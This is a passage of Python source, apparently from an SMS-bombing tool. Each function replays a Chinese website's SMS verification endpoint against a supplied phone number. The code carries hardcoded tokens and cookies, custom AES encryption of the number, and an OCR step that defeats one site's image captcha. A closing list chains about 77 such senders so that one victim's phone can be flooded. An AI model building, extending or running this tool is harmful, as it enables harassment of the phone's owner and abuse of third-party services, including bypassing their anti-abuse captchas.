            a = (a ^ 0x1b) & 0xff
        return a

    def _expand(key):
        nk = len(key) // 4
        nr = nk + 6
        w = [list(key[i:i + 4]) for i in range(0, len(key), 4)]
        for i in range(nk, 4 * (nr + 1)):
            t = list(w[i - 1])
            if i % nk == 0:
                t = t[1:] + t[:1]
                t = [SBOX[b] for b in t]
                t[0] ^= RCON[i // nk]
            elif nk > 6 and i % nk == 4:
                t = [SBOX[b] for b in t]
            w.append([w[i - nk][j] ^ t[j] for j in range(4)])
        return w

    def _enc_block(block, w, nr):
        s = list(block)
        for i in range(16):
            s[i] ^= w[i // 4][i % 4]
        for rnd in range(1, nr + 1):
            s = [SBOX[b] for b in s]
            s2 = s[:]
            for r in range(1, 4):
                for c in range(4):
                    s2[4 * c + r] = s[4 * ((c + r) % 4) + r]
            s = s2
            if rnd != nr:
                s3 = s[:]
                for c in range(4):
                    a0, a1, a2, a3 = s[4 * c], s[4 * c + 1], s[4 * c + 2], s[4 * c + 3]
                    s3[4 * c] = _xtime(a0) ^ (_xtime(a1) ^ a1) ^ a2 ^ a3
                    s3[4 * c + 1] = a0 ^ _xtime(a1) ^ (_xtime(a2) ^ a2) ^ a3
                    s3[4 * c + 2] = a0 ^ a1 ^ _xtime(a2) ^ (_xtime(a3) ^ a3)
                    s3[4 * c + 3] = (_xtime(a0) ^ a0) ^ a1 ^ a2 ^ _xtime(a3)
                s = s3
            for i in range(16):
                s[i] ^= w[4 * rnd + i // 4][i % 4]
        return bytes(s)

    def _enc(text):
        key = bytes.fromhex('4d6b6753484b4f594370346a374f614c2b426b42384f6455')
        iv = bytes.fromhex('65577734616e706b5a54423662336335')
        data = text.encode('ascii')
        padn = 16 - len(data) % 16
        data = data + bytes([padn]) * padn
        w = _expand(key)
        nr = len(w) // 4 - 1
        out = b''
        prev = iv
        for i in range(0, len(data), 16):
            blk = bytes(a ^ b for a, b in zip(data[i:i + 16], prev))
            e = _enc_block(blk, w, nr)
            out += e
            prev = e
        return base64.b64encode(out).decode()

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'User-Agent': 'Mozilla/5.0 (Linux; Android 16; PKW110 Build/BP2A.250605.015; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36 uni-app Html5Plus/1.0',
        'Content-Type': 'application/json',
        'x-device-id': '9938ba09309274d5e802bc4ad97ce979b',
        'x-device-type': 'adr',
        'x-app-version': '2.0.48',
    })

    if dry_run:
        try:
            r = s.get('https://ngssa.caizidao.com.cn/', timeout=10)
            logger.info(f'caizhidao dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'caizhidao dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://ngssa.caizidao.com.cn/ngssa/api/auth/sms/v1/send',
                   json={'mobile': _enc(str(phone)), 'type': '0'}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'caizhidao失败：请求异常 {e}')
        return None

    logger.info(f'----caizhidao{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') == 1000 and j.get('message') == '请求成功':
        return body
    logger.info(f'caizhidao失败：{j.get("message") or str(j)[:120]}')
    return None


def douya(tab, browser, phone, dry_run=True):
    """259 豆芽（developer.douya.wang）——来自 GitHub LIuBaiDATA/data sub_2.py 的 send_douya 捕获重放

    2026-12-26 实测（随机 138 手机号 + 非法号 12345 双测）：
      POST https://developer.douya.wang/v2.0.0/api/common/smscode/code
        form: phone=<phone>&role=app
        headers: Secret-Token / Sign-Token / Auth-Token: false / App-Id / Cookie
        -> {"return_code":0,"msg":"请求成功","data":{"send_result":"0","content":"返回码：0,短信提交成功","signature":"【北京中青博亚】"}}
      非法号 12345 -> {"return_code":1,"msg":"手机号格式不正确"}

    注：响应 Content-Type 是 text/html（正文其实是 JSON），cf_probe 因此判 BLOCKED；
    按 README「已知非 JSON 接口走临时分支预检」用 precheck.py 验的云端。
    成功判定：return_code == 0 且 msg == '请求成功'。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'douya失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'User-Agent': 'Mozilla/5.0 (Linux; Android 16; PJE110 Build/TP1A.220905.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36 uni-app (Immersed/40.0) Html5Plus/1.0',
        'Secret-Token': '4a9924aa8bb842c0cb8f60e6d7068572|1781166568',
        'Sign-Token': 'c506f370491e377e81cef4666da524c3',
        'Auth-Token': 'false',
        'App-Id': '1044720160455280',
        'Cookie': 'acw_tc=76b20f7917811665514287004ee9644f2f2e44b5f9df6bbd7e554632d5c10f',
    })

    if dry_run:
        try:
            r = s.get('https://developer.douya.wang/', timeout=10)
            logger.info(f'douya dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'douya dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://developer.douya.wang/v2.0.0/api/common/smscode/code',
                   data={'phone': phone, 'role': 'app'}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'douya失败：请求异常 {e}')
        return None

    logger.info(f'----douya{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('return_code') == 0 and j.get('msg') == '请求成功':
        return body
    logger.info(f'douya失败：{j.get("msg") or str(j)[:120]}')
    return None


def jd121(tab, browser, phone, dry_run=True):
    """261 JD121（jdapi.jd121.cn）——joyear08/sms-boom sms.py 的 send_041 捕获重放

    2026-12-27 实测（随机 138 手机号 + 非法号 12345 双测）：
      GET https://jdapi.jd121.cn/uc/v2/getSMSCode
        params: account=<phone>&sign_type=1&use_type=1
        headers: okhttp/4.9.0, sourcetype 1025, sdkint 36, os android, brand OnePlus,
                 model PJE110, channeltype oppo100_307_1025, versioncode 84, versionname v1.8.3,
                 osversion 16, username ''
        -> {"code":0,"message":"Success","data":{"mobile":"138****9290"}}     # 成功
      非法号 12345 -> {"code":100009001,"message":"需要图形验证","data":{"mobile":""}}

    成功判定：code == 0 且 message == 'Success'。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'jd121失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'User-Agent': 'okhttp/4.9.0',
        'Accept-Encoding': 'gzip',
        'sourcetype': '1025',
        'sdkint': '36',
        'os': 'android',
        'brand': 'OnePlus',
        'model': 'PJE110',
        'channeltype': 'oppo100_307_1025',
        'versioncode': '84',
        'versionname': 'v1.8.3',
        'osversion': '16',
        'username': '',
    })

    if dry_run:
        try:
            r = s.get('https://jdapi.jd121.cn/', timeout=10)
            logger.info(f'jd121 dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'jd121 dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.get('https://jdapi.jd121.cn/uc/v2/getSMSCode',
                  params={'account': phone, 'sign_type': '1', 'use_type': '1'}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'jd121失败：请求异常 {e}')
        return None

    logger.info(f'----jd121{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') == 0 and j.get('message') == 'Success':
        return body
    logger.info(f'jd121失败：{j.get("message") or str(j)[:120]}')
    return None


def cp17500(tab, browser, phone, dry_run=True):
    """262 17500彩票（login.17500.cn）——B线扫描 chinaz 排行榜时发现的登录短信接口

    2026-12-27 实测（随机 138 手机号 + 非法号 12345 双测）：
      GET  https://login.17500.cn/v2/captcha/number   -> 5 位数字图形验证码 PNG（会话 cookie 绑定）
      POST https://login.17500.cn/v2/sms/send
        form: phone=<phone>&xfrom=&captcha=<图形码>
        -> {"status":1,"msg":"发送成功"}              # 成功
      非法号 12345 -> {"status":0,"msg":"手机号输入有误"}
      空验证码 -> {"status":0,"msg":"验证码不正确或已过期"}

    图形码用 ddddocr 识别（requirements 里已有 ddddocr==1.5.5 / Pillow）；
    验证码一次性（发送成功后作废），识别错误就换一张重试，最多 5 次。
    成功判定：status == 1。
    """
    try:
        import requests
        import ddddocr
    except Exception as e:
        logger.info(f'cp17500失败：缺少依赖（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36',
        'Referer': 'https://login.17500.cn/v2/user/login.html',
        'Origin': 'https://login.17500.cn',
    })

    if dry_run:
        try:
            r = s.get('https://www.17500.cn/', timeout=10)
            logger.info(f'cp17500 dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'cp17500 dry-run：连通性检查异常 {e}')
        return None

    try:
        ocr = ddddocr.DdddOcr(show_ad=False)
    except Exception as e:
        logger.info(f'cp17500失败：ddddocr 初始化异常 {e}')
        return None

    for attempt in range(5):
        try:
            r = s.get('https://login.17500.cn/v2/captcha/number', timeout=15, verify=False)
            code = ocr.classification(r.content)
            if not code:
                continue
            rr = s.post('https://login.17500.cn/v2/sms/send',
                        data={'phone': phone, 'xfrom': '', 'captcha': code},
                        timeout=15, verify=False)
            body = rr.text
            logger.info(f'cp17500 attempt {attempt} code={code} -> {body[:160]}')
            try:
                j = rr.json()
            except Exception:
                continue
            if j.get('status') == 1:
                return body
        except Exception as e:
            logger.info(f'cp17500 attempt {attempt} 异常：{e}')
    return None


def hqew(tab, browser, phone, dry_run=True):
    """263 华强电子网（www.hqew.com）—— crawl3_s16 新种子（chinaz 行业榜）扫描发现

    2026-12-27 实测（随机 138 手机号 + 非法号 12345 双测）：
      POST https://www.hqew.com/home2019/AjaxSendSms
        form: mobile=<phone>
        -> {"StatusCode":0,"Message":"JK<hex>","Sign":"<hex>"}   # 成功
      非法号 12345 -> {"StatusCode":1,"Message":"手机号格式不正确"}
    cf_probe PASS（SIN，200，3940ms）。

    成功判定：StatusCode == 0。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'hqew失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36',
        'Referer': 'https://www.hqew.com/',
        'X-Requested-With': 'XMLHttpRequest',
    })

    if dry_run:
        try:
            r = s.get('https://www.hqew.com/', timeout=10)
            logger.info(f'hqew dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'hqew dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://www.hqew.com/home2019/AjaxSendSms',
                   data={'mobile': phone}, timeout=15, verify=False)
        body = r.text
    except Exception as e:
        logger.info(f'hqew失败：请求异常 {e}')
        return None

    logger.info(f'----hqew{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('StatusCode') == 0:
        return body
    logger.info(f'hqew失败：{j.get("Message") or str(j)[:120]}')
    return None


def ccianet(tab, browser, phone, dry_run=True):
    """264 中国日用玻璃协会（www.ccianet.cn）—— crawl3_s16 新种子（chinaz 行业榜）扫描发现

    2026-12-27 实测（随机 138 手机号 + 非法号 12345 双测）：
      POST https://www.ccianet.cn/home/member/send_sms_code
        form: mobile=<phone>
        -> {"code":200,"msg":"验证码发送成功"}       # 成功
      非法号 12345 -> {"code":400,"msg":"手机号格式不正确"}
      phone 字段 -> {"code":400,"msg":"手机号格式不正确"}
      短时间连发 -> {"code":400,"msg":"操作过于频繁，请稍后再试"}
    cf_probe PASS（SIN，200，1666ms）。

    成功判定：code == 200。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'ccianet失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36',
        'Referer': 'https://www.ccianet.cn/',
        'X-Requested-With': 'XMLHttpRequest',
    })

    if dry_run:
        try:
            r = s.get('https://www.ccianet.cn/', timeout=10)
            logger.info(f'ccianet dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'ccianet dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://www.ccianet.cn/home/member/send_sms_code',
                   data={'mobile': phone}, timeout=15, verify=False)
        body = r.text
    except Exception as e:
        logger.info(f'ccianet失败：请求异常 {e}')
        return None

    logger.info(f'----ccianet{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') == 200:
        return body
    logger.info(f'ccianet失败：{j.get("msg") or str(j)[:120]}')
    return None


def dlz123(tab, browser, phone, dry_run=True):
    """265 dlz123（www.dlz123.cn）—— crawl3_s16 新种子（chinaz 行业榜）扫描发现

    2026-12-27 实测（随机 138 手机号 + 非法号 12345 双测）：
      POST https://www.dlz123.cn/api/sms/send.html
        form: phone=<phone>&mobile=<phone>
        -> {"code":1,"msg":"发送成功","time":"...","data":null}    # 成功
      非法号 12345 -> {"code":0,"msg":"手机号不正确","time":"...","data":null}
    cf_probe PASS（SIN，200，1505ms）。

    成功判定：code == 1。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'dlz123失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36',
        'Referer': 'https://www.dlz123.cn/',
        'X-Requested-With': 'XMLHttpRequest',
    })

    if dry_run:
        try:
            r = s.get('https://www.dlz123.cn/', timeout=10)
            logger.info(f'dlz123 dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'dlz123 dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://www.dlz123.cn/api/sms/send.html',
                   data={'phone': phone, 'mobile': phone}, timeout=15, verify=False)
        body = r.text
    except Exception as e:
        logger.info(f'dlz123失败：请求异常 {e}')
        return None

    logger.info(f'----dlz123{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') == 1:
        return body
    logger.info(f'dlz123失败：{j.get("msg") or str(j)[:120]}')
    return None


FUNCTIONS = [xunjie, shuidi, solarbe, chem17, yolanda, eheren, eqxiu, acadsoc, draw, douban, henhuo, hujiang, cctalk, neteasecg, juhe, tanwan, qzrc, muchong, jiemo, danke, jiuwei, ixingoo, hypergryph, jihuanshe, hulian120, yinghecloud, hosian, iskytrip, starrypro, gdccdz, ycfwcx, maogp, gaodun, jinnuodai, touker, guominpension, daoran, sxweiyong, vqiot, gzjingzhen, daojia, loncin, taichangwang, magneton, cqjjb, henankejia, qdjk, qmbabys, doctorbella, chuangyinzi, tangke2023, robopoet, hhsyl, linqi, isignet, weapp91160, jiliguala, kuaishou, duodian, budingscan, zubajiezuhao, yaofangwang, ps818, caiyun, bg84185858, echoic, dianjixinli, xingzhits, mokatech, cremomo, caizhidao, douya, jd121, cp17500, hqew, ccianet, dlz123]
